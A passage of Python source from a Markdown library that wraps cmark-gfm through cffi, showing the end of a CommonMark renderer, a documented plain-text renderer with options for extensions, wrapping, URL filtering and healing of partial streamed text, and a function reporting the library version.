    from multimark import markdown_to_commonmark, markdown_to_html

    original = "**bold** and *italic*"
    normalized = markdown_to_commonmark(original)
    assert markdown_to_html(original) == markdown_to_html(normalized)
    ```

    Wrap at 80 columns for version-control-friendly output:

    ```{python}
    long_document = "This is a long sentence for demonstration. " * 10
    print(markdown_to_commonmark(long_document, width=80))
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, False, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_commonmark(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_commonmark(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)


def markdown_to_plaintext(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    width: int = 0,
    options: int = 0,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render as plain text.

    Removes heading, emphasis, link, and code delimiters while preserving their
    text. Link destinations and image URLs are omitted; image descriptions are
    retained. Lists keep their markers and indentation, and paragraphs remain
    separated by blank lines.

    GFM tables retain pipe-table syntax, task lists retain checkbox markers, and
    strikethrough text is surrounded by single tildes. Math keeps its TeX source
    between `$` or `$$` delimiters. Enabled footnotes retain numbered references
    and definitions. Raw HTML blocks, including their text, are omitted; inline
    HTML tags are omitted without removing surrounding text.

    Parameters
    ----------
    text : str
        The Markdown string to parse and render. Must be a Python `str`.

    hardbreaks : bool
        Render soft line breaks as hard breaks (newlines). By default, this is
        `False`. When enabled, width-based wrapping is disabled.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    unsafe : bool
        Raw HTML is always omitted, regardless of this flag. By default, this is
        `False`.

    footnotes : bool
        Enable footnote syntax parsing. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable. Valid names are `"table"`,
        `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and `"math"`.

    width : int
        The column at which to wrap output lines. Set to `0` (the default) to disable
        line wrapping entirely and preserve soft line breaks. With a positive width,
        soft line breaks become spaces before wrapping. Code blocks are not wrapped.
        Ignored when `hardbreaks=True`.

    options : int
        An integer bitmask of `Options` flags (e.g., `Options.SMART | Options.UNSAFE`).
        Merged via OR with any boolean keyword arguments set to `True`.
        Defaults to `0`. `Options.NOBREAKS` converts soft line breaks to spaces and
        disables automatic wrapping.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point (see
        `markdown_to_html()`). Plain text has no URLs in it, so the output is the same
        either way, but it's accepted so that the same arguments work with every
        renderer. By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. When both styles are provided, they
    are merged via OR. See `markdown_to_html()` for a detailed explanation.

    Returns
    -------
    str
        The rendered text, including a trailing newline. Empty input returns
        `"\\n"`. Output whitespace is not stripped.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `url_filter` returns something other than a `str` or
        `None`.
    ValueError
        If `extensions=` names an extension that multimark doesn't have.

    Examples
    --------
    Remove inline formatting:

    ```{python}
    from multimark import markdown_to_plaintext

    markdown_to_plaintext("**Hello**, *world*!")
    ```

    Wrap readable text at 72 columns:

    ```{python}
    markdown_to_plaintext("A paragraph with **bold** text. " * 5, width=72)
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, False, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_plaintext(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            try:
                return ffi.string(result_ptr).decode("utf-8", errors="replace")
            finally:
                lib.free(result_ptr)
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_plaintext(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            try:
                return ffi.string(result_ptr).decode("utf-8", errors="replace")
            finally:
                lib.free(result_ptr)
        finally:
            lib.cmark_node_free(node)


def cmark_version() -> str:
    """Return the version string of the vendored cmark-gfm library.

    Reports the version of the bundled cmark-gfm C library that multimark was compiled
    against. This is useful for debugging or confirming which release of the underlying
    parser is in use.

    Returns
    -------
    str
        A version string in the format `"X.Y.Z.gfm.N"` (e.g., `"0.29.0.gfm.13"`).

    Examples
    --------
    ```{python}
    from multimark import cmark_version

    cmark_version()
    ```
    """
    return ffi.string(lib.cmark_version_string()).decode("utf-8")
